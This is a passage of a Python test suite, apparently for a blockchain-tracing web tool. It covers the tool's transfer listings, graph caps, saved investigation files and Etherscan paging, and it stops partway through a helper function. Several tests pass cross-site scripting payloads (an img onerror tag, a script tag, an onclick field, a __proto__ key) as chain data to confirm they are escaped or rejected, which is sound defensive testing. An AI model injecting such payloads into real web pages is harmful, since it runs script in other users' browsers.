check("after the first layout a node can be dragged anywhere: hierarchical layout and physics off, positions kept",
      "freeLayout();" in html99 and "hierarchical:{enabled:false}" in free99
      and "network.setOptions({physics:{enabled:false}})" in free99 and "nodes.update(" in free99)
check("the arrows stretch and compress along the flow around the investigated address",
      'id="wider"' in html99 and 'id="narrower"' in html99 and "x:c.x+(v.x-c.x)*f" in spread99
      and "spread(1.3)" in html99 and "spread(1/1.3)" in html99)


# ---------------------------------------------------------------- add-step-trace-ui 2.2
section("100. Step tracing: the panel's Overview / Transfers tabs (add-step-trace-ui 2.2)")
import json as json100, shutil as shutil100, subprocess as sp100
html100 = html99

def js_decl100(name):
    """A top-level `const name=` or `function name(` of the page script, up to the next top-level line."""
    m = re99.search(r"\n((?:const |async function |function )" + name + r"\b.*?)(?=\n(?:async function |function |const |let |//|\$\())",
                    html100, re99.S)
    return m.group(1) if m else ""

insp100, open100, load100 = js_fn99("inspect"), js_fn99("openTransfers"), js_fn99("loadTransfers")
check("clicking an address opens the panel with an Overview and a Transfers tab; the profile cards fill Overview",
      "sideTabs()" in insp100 and "bindSideTabs(addr)" in insp100 and "$('#sideOverview').innerHTML=h" in insp100
      and 'data-st="overview">Overview<' in html100 and 'data-st="transfers">Transfers<' in html100)
check("a response for a node no longer open is dropped (Overview and Transfers)",
      "if(seq!==inspectSeq) return;" in insp100 and "if(txs!==s) return;" in load100)
check("exchanges, mixers, bridges and cut histories read the listing only on Load transfers",
      "HEAVY_TYPES=['exchange','mixer','bridge']" in html100 and "!!n.history_cut" in js_fn99("heavyNode")
      and "heavyNode(txs.addr)&&!txs.asked" in open100 and "Load transfers" in open100
      and open100.find("return;") < open100.rfind("loadTransfers()"))
check("the listing asks /api/transfers with view, direction, noise, page and counterparty; repeat asks use the cache",
      all(k in js_fn99("transfersUrl") for k in ("'/api/transfers?'", "view:s.view", "direction:s.direction",
                                                  "noise:s.noise", "page:s.page", "p.set('counterparty'"))
      and "txCache.get(url)" in load100 and "cacheTx(url,r)" in load100 and "txCache.set(url,r)" in js_fn99("cacheTx"))

defs100 = "\n".join(js_decl100(n) for n in (
    "esc", "safeUrl", "short", "fmtTs", "pill", "card", "TX_EXPLORER", "txUrl", "NOISE_NAME", "fmtVal",
    "shortCp", "hiddenText", "cpCell", "addLabel", "groupId", "transfersHtml"))
EVIL100 = "<img src=x onerror=alert(1)>"
listing100 = {"chain": "eth", "symbol": EVIL100, "total": 2, "page": 1, "pages_total": 3,
              "hidden": {"dust": 640, "lookalike": 9, "fake_token": 0}, "note": None,
              "history_cut": {"note": "cut " + EVIL100},
              "rows": [{"key": "k", "hash": '"><script>alert(2)</script>', "from": "0xa", "to": EVIL100,
                        "direction": "out", "counterparty": EVIL100, "value": 2, "symbol": EVIL100,
                        "timestamp": 1708000000, "noise": None, "cp_label": EVIL100, "cp_type": "exchange"},
                       {"key": "k2", "hash": "0xh", "from": "0xb", "to": "0xa", "direction": "in",
                        "counterparty": "0xb", "value": 0.00001, "symbol": "ETH", "timestamp": 1707000000,
                        "noise": "dust", "cp_label": None, "cp_type": "unknown"}],
              "groups": [{"counterparty": EVIL100, "direction": "out", "count": 3, "total": 40.0,
                          "symbol": EVIL100, "first": 1, "last": 2, "cp_label": EVIL100, "cp_type": EVIL100,
                          "keys": []}]}
state100 = {"view": "chronology", "direction": "both", "counterparty": "", "noise": "hide", "page": 1}
node100 = shutil100.which("node")
if node100 and "function transfersHtml(" in defs100:
    script100 = (defs100 + "\nconst r=" + json100.dumps(listing100) + ", s=" + json100.dumps(state100) + ";\n"
                 "process.stdout.write(JSON.stringify([transfersHtml(r,s), transfersHtml(r,{...s,view:'counterparty'}),"
                 " transfersHtml(r,{...s,noise:'show'})]));")
    out100 = sp100.run([node100, "-"], input=script100, capture_output=True, text=True, timeout=30)
    chrono100, groups100, shown100 = (json100.loads(out100.stdout) if out100.returncode == 0 else ["", "", ""])
    check("the Transfers tab shows a hostile symbol, label, address and hash as text (both views)",
          chrono100 and groups100 and "<img" not in chrono100 + groups100 and "<script" not in chrono100
          and "&lt;img src=x onerror=alert(1)&gt;" in chrono100 and "&lt;img" in groups100,
          out100.stderr[:300] or chrono100[:300])
    check("hidden rows counted by reason, cut note, noise marked, explorer link and paging shown",
          "hidden: 640 dust, 9 lookalike" in chrono100 and "fake token" not in chrono100
          and "History cut" in chrono100 and 'class="noise"' in chrono100
          and 'href="https://etherscan.io/tx/0xh"' in chrono100 and "page 1 of 3" in chrono100
          and 'id="txPrev" disabled' in chrono100, chrono100[:400])
    check("with noise shown the counts say shown, not hidden",
          "noise shown: 640 dust, 9 lookalike" in shown100 and "hidden:" not in shown100, shown100[:300])
else:
    check("the Transfers tab escapes chain text (node not found: source check only)",
          "esc(x.symbol)" in defs100 and "safeUrl(txUrl(x.hash,r.chain))" in defs100 and "esc(r.note)" in defs100)


# ---------------------------------------------------------------- add-step-trace-ui 2.3
section("101. Step tracing: ticks, groups, Add all, no duplicates, caps (add-step-trace-ui 2.3)")
from chainrecon import steptrace as st101
rows101 = st101.annotate([{"hash": "0xh", "from": "0xAbC", "to": "0xDeF", "value": 1, "timestamp": 1}], "0xabc", "eth")
check("listed rows carry from / to in the spelling of the key, so the page draws one node per address",
      rows101[0]["from"] == "0xabc" and rows101[0]["to"] == "0xdef" and rows101[0]["key"].startswith("0xh:0xabc:0xdef:"),
      str(rows101))

defs101 = "\n".join(js_decl100(n) for n in ("short", "STEP_ROW", "LIMITS", "LIMITS_MAX", "drawnSet", "autoSummaries", "withAutoSummaries", "txCount", "journalGraph", "capRefusal", "addStep"))
node101 = shutil100.which("node")
if node101 and "function capRefusal(" in defs101 and "function addStep(" in defs101:
    script101 = defs101 + r"""
let journal=null, redraws=0; function redraw(){ redraws++; }
const row=(i,from,to)=>({key:'k'+i,hash:'h'+i,from,to,value:1,symbol:'ETH',timestamp:i,counterparty:to,cp_type:'unknown',cp_label:null});
const out={};
// 295 addresses: the seed and 294 receivers of earlier steps
journal={seed:'s',chain:'eth',asset:'eth',fanout:1000,steps:[{address:'s',keys:[],edges:[]}]};   // no summaries here
for(let i=0;i<294;i++){ const r=row(i,'s','a'+i); journal.steps[0].keys.push(r.key); journal.steps[0].edges.push(r); }
const ten=[...Array(10)].map((_,i)=>row(1000+i,'s','n'+i));
out.refused=addStep('s',ten); out.stepsAfterRefusal=journal.steps.length; out.redrawsAfterRefusal=redraws;
out.five=addStep('s',ten.slice(0,5)); out.stepsAfterFive=journal.steps.length;
out.again=addStep('s',ten.slice(0,5)); out.stepsAfterAgain=journal.steps.length;
out.lastKeys=journal.steps[journal.steps.length-1].keys;
// 3000 transfers: an auto trace of 2999 on one arrow, then two more rows
journal={seed:'s',chain:'eth',asset:'eth',steps:[{auto:true,address:'s',graph:{symbol:'ETH',
  nodes:[{id:'s',short:'s',type:'unknown'},{id:'b',short:'b',type:'unknown'}],edges:[{from:'s',to:'b',value:1,tx:2999}]}}]};
out.txRefused=addStep('s',[row(1,'s','c'),row(2,'s','c')]);
out.txOne=addStep('s',[row(1,'s','c')]);
process.stdout.write(JSON.stringify(out));
"""
    o101 = sp100.run([node101, "-"], input=script101, capture_output=True, text=True, timeout=30)
    r101 = json100.loads(o101.stdout) if o101.returncode == 0 else {}
    check("past the address cap the addition is refused whole, naming the cap and the count",
          r101.get("refused") == {"added": 0, "refused": "the graph holds at most 300 addresses (295 now); nothing added"}
          and r101.get("stepsAfterRefusal") == 1 and r101.get("redrawsAfterRefusal") == 0,
          o101.stderr[:300] or str(r101)[:300])
    check("within the caps the transfers are one step; the same transfers again add nothing",
          r101.get("five") == {"added": 5, "refused": None} and r101.get("stepsAfterFive") == 2
          and r101.get("again") == {"added": 0, "refused": None} and r101.get("stepsAfterAgain") == 2
          and r101.get("lastKeys") == ["k1000", "k1001", "k1002", "k1003", "k1004"], str(r101)[:300])
    check("the transfer cap counts the auto trace's transfers: 2999 + 2 refused, 2999 + 1 added",
          r101.get("txRefused") == {"added": 0, "refused": "the graph holds at most 3000 transfers (2999 now); nothing added"}
          and r101.get("txOne") == {"added": 1, "refused": None}, str(r101)[:300])

    pk101 = {"on": ["k2"], "rows": ["k"], "groups": ["out|" + EVIL100]}
    script101b = (defs100 + "\nconst r=" + json100.dumps(listing100) + ", s=" + json100.dumps(state100) +
                  ", pk=" + json100.dumps(pk101) + ";\nprocess.stdout.write(JSON.stringify([transfersHtml(r,s,pk),"
                  " transfersHtml(r,{...s,view:'counterparty'},pk), transfersHtml(r,{...s,noise:'show'})]));")
    o101b = sp100.run([node101, "-"], input=script101b, capture_output=True, text=True, timeout=30)
    ch101, gr101, none101 = json100.loads(o101b.stdout) if o101b.returncode == 0 else ["", "", ""]
    check("rows and groups have ticks: ticked ones checked, ones on the graph checked and disabled",
          'class="txpick" data-k="k" checked>' in ch101 and 'data-k="k2" checked disabled title="on the graph"' in ch101
          and 'class="txgpick" data-g="out|&lt;img src=x onerror=alert(1)&gt;" checked>' in gr101
          and "<img" not in ch101 + gr101, o101b.stderr[:300] or ch101[:300])
    check("the panel offers Add to graph with the tick count, Add all outgoing and Add all incoming",
          '<button id="txAdd">Add to graph (2)</button>' in ch101 and 'id="txAllOut"' in ch101 and 'id="txAllIn"' in ch101
          and "noise left out" in ch101 and '<button id="txAdd" disabled>Add to graph</button>' in none101
          and "noise left out" not in none101, ch101[-600:])
else:
    check("caps and ticks are in the page (node not found: source check only)",
          "LIMITS={nodes:300,transfers:3000,fanout:20}" in html99 and "capRefusal(journal,step)" in js_fn99("addStep"))

add101, all101, rows101s = js_fn99("addPicked"), js_fn99("addAll"), js_fn99("listingRows")
check("ticked groups are checked against the caps on their keys before their rows are read",
      0 < add101.find("capRefusal(") < add101.find("listingRows(") and "if(pre){" in add101)
check("Add all reads every page of one direction, ignores the filters, and stops reading once past the cap",
      "listingRows(s,{direction,counterparty:''})" in all101 and "out.length>limit" in rows101s
      and "limit=LIMITS.transfers+onGraph().size" in rows101s and "ADD_PER_PAGE" in rows101s)
check("a recorded step empties the ticks and redraws the listing; Undo redraws it too",
      "picks={rows:new Map(),groups:new Map()}" in js_fn99("finishAdd") and "openTransfers()" in js_fn99("undoStep"))



# ---------------------------------------------------------------- add-step-trace-ui 2.4
section("102. Step tracing: one arrow per (from, to, symbol), its transactions in the panel (add-step-trace-ui 2.4)")
defs102 = "\n".join(js_decl100(n) for n in (
    "esc", "safeUrl", "short", "fmtTs", "fmtUsd", "pill", "card", "kv", "TX_EXPLORER", "txUrl", "NOISE_NAME", "fmtVal",
    "shortCp", "STEP_ROW", "LIMITS", "LIMITS_MAX", "drawnSet", "autoSummaries", "withAutoSummaries", "txCount", "journalGraph", "arrowCount", "arrowLabel", "arrowHtml"))
node102 = shutil100.which("node")
if node102 and "function arrowHtml(" in defs102 and "function journalGraph(" in defs102:
    script102 = defs102 + "\nconst EVIL=" + json100.dumps(EVIL100) + r""";
const row=(i,from,to,sym,v)=>({key:'k'+i,hash:'0xh'+i,from,to,value:v,symbol:sym,timestamp:1700000000+i,counterparty:to,cp_type:'unknown',cp_label:null});
const J={seed:'a',chain:'tron',asset:'usdt',steps:[{address:'a',keys:['k1','k2','k3','k4','k5'],
  edges:[row(1,'a','b','USDT',1.5),row(2,'a','b','USDT',2),row(3,'a','b','USDT',0.5),row(4,'a','b','USDC',7),row(5,'a','c','USDT',4)]}]};
const g=journalGraph(J);
const ab=g.edges.find(e=>e.to==='b'&&e.symbol==='USDT'), one=g.edges.find(e=>e.to==='c');
// an auto trace arrow of 4 tx with one row added on top: counted 4, not 5
const A={seed:'a',chain:'eth',asset:'eth',steps:[{auto:true,address:'a',graph:{symbol:'ETH',
  nodes:[{id:'a',short:'a',type:'unknown'},{id:'b',short:'b',type:'unknown'}],edges:[{from:'a',to:'b',value:9,tx:4,usd:20}]}},
  {address:'b',keys:['k9'],edges:[row(9,'a','b','ETH',1)]}]};
const ga=journalGraph(A).edges[0];
const evil={from:EVIL,to:'b',symbol:EVIL,value:3,tx:2,rows:[]};
process.stdout.write(JSON.stringify({arrows:g.edges.length, label:arrowLabel(ab,''), one:arrowLabel(one,''),
  count:arrowCount(ab), oneCount:arrowCount(one), autoLabel:arrowLabel(ga,'ETH'), autoCount:arrowCount(ga),
  html:arrowHtml(ab,ab.rows,'tron'),
  evil:arrowHtml(evil,[{key:'x',hash:'"><script>alert(2)</script>',value:1,symbol:EVIL,timestamp:1,noise:'dust'}],'eth',
                 {note:EVIL,error:EVIL,more:500})}));
"""
    o102 = sp100.run([node102, "-"], input=script102, capture_output=True, text=True, timeout=30)
    r102 = json100.loads(o102.stdout) if o102.returncode == 0 else {}
    check("three USDT payments from A to B are one arrow reading '<total> USDT ×3'; another symbol or receiver is its own arrow",
          r102.get("arrows") == 3 and r102.get("label") == "4 USDT ×3" and r102.get("count") == 3
          and r102.get("one") == "4 USDT" and r102.get("oneCount") == 1, o102.stderr[:300] or str(r102)[:300])
    check("an auto-trace arrow keeps its own count and USD; a row added on top is listed, not counted twice",
          r102.get("autoLabel") == "9 ETH ×4  ≈$20.00" and r102.get("autoCount") == 4, str(r102)[:300])
    html102 = r102.get("html", "")
    check("the arrow's panel lists each transaction, newest first, with time, value and an explorer link",
          html102.count("https://tronscan.org/#/transaction/0xh") == 3
          and html102.find("0xh3") < html102.find("0xh2") < html102.find("0xh1") and "Arrow · 3 transactions" in html102
          and "2023-11-14" in html102, html102[:400])
    evil102 = r102.get("evil", "")
    check("the arrow's panel shows a hostile symbol, address, hash and note as text",
          evil102 and "<img" not in evil102 and "<script" not in evil102 and "&lt;img src=x onerror=alert(1)&gt;" in evil102
          and "the first 1 of 500" in evil102, evil102[:400])
else:
    check("arrows are grouped and their panel escapes chain text (node not found: source check only)",
          "arrowLabel(e,g.symbol)" in html99 and "safeUrl(txUrl(r.hash,c))" in html99)

render102, insp102 = js_fn99("renderGraph"), js_fn99("inspectArrow")
check("an arrow of one transaction opens it on the explorer; of several, lists them in the panel; CoinJoin keeps its own",
      "if(arrowCount(e)>1){ inspectArrow(e); return; }" in render102 and "txUrl(h," in render102
      and "edgeUrl(e.from,e.to)" in render102 and "btcTx(cj.txids[0])" in render102
      and render102.find("if(cj)") < render102.find("arrowCount(e)>1){"))
check("an auto-trace arrow reads its transactions from the lighter end, once, filtered to the other end; journal arrows ask nothing",
      "const auto=!!e.auto||!e.rows;" in insp102 and "if(!auto){ show(e.rows); return; }" in insp102 and "counterparty:e.from" in insp102
      and "counterparty:e.to" in insp102 and "txCache.get(url)" in insp102 and "fromHeavy&&toHeavy" in insp102
      and "arrowLoad" in insp102)
check("a node click drops an arrow listing still on its way",
      "arrowSeq++" in js_fn99("inspect") and "arrowSeq++" in js_fn99("inspectCoinjoin")
      and "seq===arrowSeq" in insp102)


# ---------------------------------------------------------------- add-step-trace-ui 2.5
section("103. Step tracing: notes, Save investigation / Open, unload warning (add-step-trace-ui 2.5)")
defs103 = "\n".join(js_decl100(n) for n in (
    "esc", "safeUrl", "card", "kv", "short", "STEP_ROW", "LIMITS", "LIMITS_MAX", "drawnSet", "autoSummaries", "withAutoSummaries", "txCount", "journalGraph", "EXPLORER", "NON_EVM",
    "NOTE_MAX", "INV_FORMAT", "CHAINS", "NODE_FIELDS", "ARROW_FIELDS", "ROW_FIELDS", "isObj", "own", "fieldOk",
    "shaped", "capsText", "investigationFile", "readInvestigation", "openedHtml"))
node103 = shutil100.which("node")
if node103 and "function readInvestigation(" in defs103 and "function investigationFile(" in defs103:
    script103 = defs103 + "\nconst EVIL=" + json100.dumps(EVIL100) + r""";
const row=(i,from,to,sym,v)=>({key:'k'+i,hash:'0xh'+i,from,to,value:v,symbol:sym,timestamp:1700000000+i,counterparty:to,cp_type:'exchange',cp_label:EVIL});
const J={seed:'TA',chain:'tron',asset:'usdt',dirty:true,notes:Object.assign(Object.create(null),{TA:'victim wallet',TB:EVIL,TGONE:'undone'}),
  steps:[{address:'TA',keys:['k1','k2'],edges:[row(1,'TA','TB','USDT',2),row(2,'TA','TB','USDT',3)]},
         {address:'TB',keys:['k3'],edges:[row(3,'TB','TC','USDT',5)]}]};
const out={}, refuse=(name,text)=>{ try{ readInvestigation(text); out[name]='opened'; }catch(e){ out[name]=e.message; } };
const file=investigationFile(J), text=JSON.stringify(file);
const back=readInvestigation(text).journal, g0=journalGraph(J), g1=journalGraph(back);
out.same=JSON.stringify(g0)===JSON.stringify(g1);
out.notes=Object.keys(back.notes).sort().join(',');
out.head=[file.chainrecon_steps,file.chain,file.asset,file.seed,/^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$/.test(file.saved)];
out.dirty=back.dirty;
// an auto trace as step 0: kept fields only, the same drawing
const A={seed:'0xa',chain:'eth',asset:'native',notes:Object.create(null),steps:[{auto:true,address:'0xa',graph:{symbol:'ETH',direction:'out',history_cut:[],
  nodes:[{id:'0xa',short:'0xa',type:'unknown',label:null,root:true,level:0,onclick:'alert(1)'},{id:'0xb',short:'0xb',type:'exchange',label:EVIL,level:1}],
  edges:[{from:'0xa',to:'0xb',value:9,tx:4,usd:20,extra:{a:1}}]}}]};
const ab=readInvestigation(JSON.stringify(investigationFile(A))).journal.steps[0].graph;
out.autoKept=!('onclick' in ab.nodes[0])&&!('extra' in ab.edges[0])&&ab.nodes[1].label===EVIL&&ab.edges[0].tx===4;
// tampered files
const many=JSON.parse(text); many.steps[1].edges=Array.from({length:5000},(_,i)=>row(100+i,'TB','TX'+i,'USDT',1));
many.steps[1].keys=many.steps[1].edges.map(r=>r.key); refuse('caps',JSON.stringify(many));
const wide=JSON.parse(JSON.stringify(investigationFile(A))); wide.steps[0].graph.nodes=Array.from({length:301},(_,i)=>({id:'n'+i}));
refuse('nodes',JSON.stringify(wide));
const huge=JSON.parse(text); huge.steps[1].edges=Array.from({length:10001},(_,i)=>row(100+i,'TB','TX'+i,'USDT',1));
huge.steps[1].keys=huge.steps[1].edges.map(r=>r.key); refuse('max',JSON.stringify(huge));
const t=f=>{ const x=JSON.parse(text); f(x); return JSON.stringify(x); };
refuse('chain',t(x=>x.chain='dogechain'));
refuse('format',t(x=>x.chainrecon_steps=3));
refuse('long',t(x=>x.notes.TA='x'.repeat(2001)));
refuse('value',t(x=>x.steps[0].edges[0].value='2'));
refuse('dup',t(x=>{x.steps[1].edges[0].key='k1'; x.steps[1].keys=['k1'];}));
refuse('keys',t(x=>x.steps[0].keys=['k2','k1']));
refuse('offgraph',t(x=>x.notes.TZ='who'));
refuse('proto','{"chainrecon_steps":1,"chain":"tron","asset":"usdt","seed":"TA","steps":[],"notes":{"__proto__":"x"}}');
refuse('json','{"chainrecon_steps":1,');
refuse('autolater',t(x=>x.steps.push({auto:true,address:'TA',graph:{symbol:'X',direction:'out',nodes:[],edges:[]}})));
out.html=openedHtml(back,EVIL,EVIL);
process.stdout.write(JSON.stringify(out));
"""
    o103 = sp100.run([node103, "-"], input=script103, capture_output=True, text=True, timeout=30)
    r103 = json100.loads(o103.stdout) if o103.returncode == 0 else {}
    check("a saved file opens to the same graph and notes; a note for an undone address is not saved",
          r103.get("same") is True and r103.get("notes") == "TA,TB" and r103.get("dirty") is False
          and r103.get("head") == [2, "tron", "usdt", "TA", True], o103.stderr[:300] or str(r103)[:300])
    check("an auto trace opens as step 0 with only the known fields of its nodes and arrows",
          r103.get("autoKept") is True, str(r103)[:300])
    check("a file with 5000 transfers or 302 addresses is refused whole under the default caps, naming the option to raise",
          "start the server with --graph-transfers 5002 or more" in r103.get("caps", "")
          and "start the server with --graph-nodes 302 or more" in r103.get("nodes", ""),
          str((r103.get("caps"), r103.get("nodes"))))
    check("a file past the maximum caps (10001 transfers) exceeds the graph caps",
          r103.get("max") == "the file exceeds the graph caps (at most 1000 addresses and 10000 transfers)", str(r103.get("max")))
    bad103 = {k: r103.get(k, "") for k in ("chain", "format", "long", "value", "dup", "keys", "offgraph", "proto", "json", "autolater")}
    check("a tampered file is refused with its reason: unknown chain, format, long note, text for a number, "
          "a transfer twice, keys out of step, a note off the graph, __proto__, broken JSON, a late auto step",
          bad103["chain"] == "unknown chain" and "format 1 or 2" in bad103["format"] and "longer than 2000" in bad103["long"]
          and bad103["value"] == "a transfer has a bad value" and bad103["dup"] == "a transfer is listed twice"
          and "keys do not match" in bad103["keys"] and "not on the graph" in bad103["offgraph"]
          and "not on the graph" in bad103["proto"] and bad103["json"] == "not a JSON file"
          and "first step" in bad103["autolater"], str(bad103)[:600])
    html103 = r103.get("html", "")
    check("the opened file's name, notes and labels are shown as text",
          html103 and "<img" not in html103 and html103.count("&lt;img src=x onerror=alert(1)&gt;") >= 2
          and "victim wallet" in html103 and "nothing was fetched" in html103, html103[:400])
else:
    check("the saved file is checked in the page (node not found: source check only)",
          "function readInvestigation(" in html99 and "capsText" in html99)

open103, onfile103 = js_fn99("openInvestigation"), html99[html99.find("$('#openFile').onchange"):html99.find("window.addEventListener('beforeunload'")]
check("Open reads the file in the browser and draws it without a request",
      "readInvestigation(text)" in open103 and "redraw()" in open103 and "f.text()" in onfile103
      and not any(x in open103 + onfile103 for x in ("api(", "fetch(", "inspect(", "dispatchEvent")), open103[:200])
check("a refused file leaves the graph as it was",
      open103.find("catch(e)") < open103.find("journal=J") and "return false;" in open103)
check("Save downloads chainrecon-steps_<chain>_<seed[:12]>.json and the page has Save investigation / Open",
      "chainrecon-steps_${J.chain}_" in js_fn99("saveInvestigation") and 'id="save"' in html99 and 'id="open"' in html99
      and 'id="openFile" type="file"' in html99)
check("each address has a note in the panel, escaped, at most 2000 characters, shown in the node's tooltip",
      "esc(noteOf(addr))" in js_fn99("noteHtml") and 'maxlength="${NOTE_MAX}"' in js_fn99("noteHtml")
      and "t.value.slice(0,NOTE_MAX)" in js_fn99("bindNote") and "noteOf(n.id)" in js_fn99("nodeTitle") and "title:nodeTitle(n)" in js_fn99("renderGraph")
      and "noteHtml(addr)" in js_fn99("inspect"))
check("the page warns before unload while steps or notes are unsaved",
      "window.addEventListener('beforeunload'" in html99 and "journal&&journal.dirty" in html99
      and "journal.dirty=true" in js_fn99("addStep") and "journal.dirty=true" in js_fn99("undoStep")
      and "J.dirty=false" in js_fn99("saveInvestigation"))


section("104. Refreshing a reference case pages Etherscan lists by the end-block cursor (widen-bybit-case-window 1.1)")
import refresh_reference_cases as rr104
from chainrecon.fetchers import etherscan as es104
A104 = "0x" + "a1" * 20
CALLS104 = []


def rows104(n, per_block=3, top=21_000_000, ts=None):
    """n rows newest first, `per_block` rows a block; internal-style twins in each block."""
    out = []
    for i in range(n):
        b = top - i // per_block
        out.append({"hash": f"0x{b:062x}{i % per_block:02x}" if per_block > 1 else f"0x{i:064x}",
                    "from": A104, "to": "0x" + "b2" * 20, "value": "1", "isError": "0",
                    "timeStamp": str(ts if ts is not None else 1_740_200_000 - i), "blockNumber": str(b)})
    return out


def call104(lists):
    def call(params):
        CALLS104.append(dict(params))
        lo, hi = int(params["startblock"]), int(params["endblock"])
        got = [t for t in lists.get(params["action"], []) if lo <= int(t["blockNumber"]) <= hi]
        got.sort(key=lambda t: int(t["blockNumber"]), reverse=params["sort"] == "desc")
        return {"status": "1", "message": "OK", "result": got[:int(params["offset"])]}
    return call


# two equal internal transfers of one transaction in the boundary block must stay two
twin104 = rows104(2300)
twin104[998] = dict(twin104[997])           # same block, same hash, from, to, value
del CALLS104[:]
got104, cut104 = rr104.eth_list(call104({"txlistinternal": twin104}), "txlistinternal", A104, 20_000_000, 21_000_000)
check("page 1 is the window's block range, newest first, 1000 rows",
      CALLS104[0] == {"module": "account", "action": "txlistinternal", "address": A104, "startblock": "20000000",
                      "endblock": "21000000", "page": "1", "offset": "1000", "sort": "desc"}, str(CALLS104[0]))
check("2300 rows are read in 3 pages, each once, not cut",
      len(CALLS104) == 3 and not cut104 and len(got104) == 2300
      and sorted(map(json72.dumps, got104)) == sorted(map(json72.dumps, twin104)), f"{len(CALLS104)} {len(got104)} {cut104}")
check("page k+1 asks endblock = the lowest block of page k",
      [c["endblock"] for c in CALLS104] == ["21000000", str(21_000_000 - 999 // 3), str(21_000_000 - 1998 // 3)],
      str([c["endblock"] for c in CALLS104]))
check("two equal transfers in the boundary block stay two",
      sum(1 for t in got104 if t == twin104[997]) == 2)

del CALLS104[:]
got104b, cut104b = rr104.eth_list(call104({"txlist": rows104(6000)}), "txlist", A104, 20_000_000, 21_000_000)
check("at 5 full pages the list is cut, the cut page kept",
      len(CALLS104) == 5 and cut104b and 4000 < len(got104b) <= 5000, f"{len(CALLS104)} {len(got104b)}")

del CALLS104[:]
got104c, cut104c = rr104.eth_list(call104({"txlist": rows104(1200, per_block=1200)}), "txlist", A104, 1, 21_000_000)
check("a full page of one block cannot move the cursor: cut, no second request",
      cut104c and len(CALLS104) == 1 and len(got104c) == 1000, f"{len(CALLS104)} {len(got104c)}")

del CALLS104[:]
nob104 = [{k: v for k, v in t.items() if k != "blockNumber"} for t in rows104(1000)]
_, cut104d = rr104.eth_list(lambda params: (CALLS104.append(params), {"result": nob104})[1], "txlist", A104, 1, 2)
check("a full page with a row without a block number is cut, not paged", cut104d and len(CALLS104) == 1)

# the case's fetcher: pages, filters by the window's time, records the cut address
case104 = {"chain": "eth", "from": "2025-02-21", "until": "2025-03-03"}
start104, end104 = rc72.window(case104)
inwin104 = rows104(2100, ts=start104 + 100)
outwin104 = rows104(5, top=21_100_000, ts=end104 + 10)


def es_call104(chain, params, *a, **k):
    if params.get("action") == "getblocknobytime":
        return {"status": "1", "result": "20000000" if params["closest"] == "after" else "21100000"}
    if params["address"].lower() == A104:
        return call104({"txlist": outwin104 + inwin104, "txlistinternal": []})(params)
    return call104({"txlist": rows104(7000)})(params)


saved104 = es104._call
try:
    es104._call = es_call104
    trunc104 = set()
    fetch104 = rr104.eth_fetcher(case104, trunc104)
    h104 = fetch104(A104.upper().replace("0X", "0x"))
    check("the fetcher keeps every row inside the window, trimmed, and none after it",
          len(h104["txlist"]) == 2100 and h104["txlistinternal"] == []
          and all(set(t) <= set(rr104.ETH_KEEP) for t in h104["txlist"]), str(len(h104["txlist"])))
    check("an address read past one page and not to the cap is not truncated", trunc104 == set(), str(trunc104))
    B104 = "0x" + "c3" * 20
    fetch104(B104)
    check("an address still full at the page cap is recorded as truncated (lowercase key)",
          trunc104 == {B104}, str(trunc104))
finally:
    es104._call = saved104


section("105. The replay answers frozen Etherscan lists page by page, past dust (widen-bybit-case-window 1.2)")
from chainrecon.fetchers import etherscan as es105
SPAM105 = "0x" + "d5" * 20
PAY105 = ["0x" + f"{0xe0 + i:02x}" * 20 for i in range(3)]
payouts105 = [etx72(10 + i, SEED72, PAY105[i], 10_000, T72 + i) for i in range(3)]
dust105 = [etx72(100 + i, SPAM105, SEED72, 0.00001, T72 + 1000 + i) for i in range(1100)]
seed105 = {"txlist": dust105 + payouts105}
extra105 = {SEED72: seed105}
extra105.update({a: {"txlist": [t]} for a, t in zip(PAY105, payouts105)})
saved105 = {n: getattr(bitcoin, n) for n in ("transfers", "change")}
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
REQ105 = []
try:
    case105 = case72("dusty", [{"kind": "fan-out", "min": 9000, "max": 11000, "at_least": 3, "source": "s"}],
                     extra105)
    raw105 = json72.loads((case105["dir"] / "case.json").read_text(encoding="utf-8"))
    raw105["depth"] = 1
    (case105["dir"] / "case.json").write_text(json72.dumps(raw105), encoding="utf-8")
    case105 = rc72.load("dusty", ROOT72)
    inner105 = rc72._page
    rc72._page = lambda rows, limit, sort, startblock=None, endblock=None: (
        REQ105.append((limit, startblock, endblock)), inner105(rows, limit, sort, startblock, endblock))[1]
    try:
        res105 = rc72.run(case105)
    finally:
        rc72._page = inner105
    check("the payouts under 1100 newer dust rows are in the tree",
          all(any(a[:10] in l for l in res105["tree"]) for a in PAY105), "\n".join(res105["tree"]))
    check("the fan-out fact holds past the dust", all(ok for _, ok, _ in rc72.facts(case105, res105)),
          str(rc72.facts(case105, res105)))
    check("the seed's txlist was read with the end-block cursor, without the network",
          any(e is not None for _, _, e in REQ105) and res105["network_calls"] == [], str(REQ105[:4]))
    page105 = rc72._page(seed105["txlist"], 1000, "desc")
    low105 = min(int(t["blockNumber"]) for t in page105)
    next105 = rc72._page(seed105["txlist"], 1000, "desc", endblock=low105)
    check("a page is the newest 1000 rows; endblock is inclusive and the next page starts at it",
          len(page105) == 1000 and page105[0]["hash"] == dust105[-1]["hash"]
          and next105[0]["blockNumber"] == str(low105) and len(next105) == 104, f"{len(next105)}")
    check("startblock bounds from below, asc sorts oldest first, the page size follows limit up to Etherscan's",
          [t["hash"] for t in rc72._page(seed105["txlist"], 5, "asc", startblock=14_000_011)]
          == [payouts105[1]["hash"], payouts105[2]["hash"]] + [d["hash"] for d in dust105[:3]]
          and len(rc72._page(seed105["txlist"], 50_000, "desc")) == min(1103, es105.MAX_OFFSET))
    nob105 = [{k: v for k, v in t.items() if k != "blockNumber"} for t in payouts105]
    check("a frozen row without a block number is kept by time",
          len(rc72._page(nob105, 1000, "desc", startblock=1, endblock=2)) == 3)
finally:
    bitcoin.transfers, bitcoin.change = saved105["transfers"], saved105["change"]


section("106. A checksummed EVM address finds its stored history: fresh, offline, extended (widen-bybit-case-window 2.2)")
from chainrecon import chains as ch106
from chainrecon.fetchers import etherscan as es106
SUM106 = "0x47666Fab8bd0Ac7003bce3f5C3585383F09486E2"
LOW106 = SUM106.lower()
pay106 = [etx72(500 + i, LOW106, "0x" + f"{0xa0 + i:02x}" * 20, 10_000, T72 + i) for i in range(3)]
dust106 = [etx72(600 + i, "0x" + "d6" * 20, LOW106, 0.00001, T72 + 100 + i) for i in range(30)]
CALLS106 = []


def txs106(address, chain="eth", limit=1000, sort="desc", startblock=None, endblock=None):
    CALLS106.append((address, startblock, endblock))
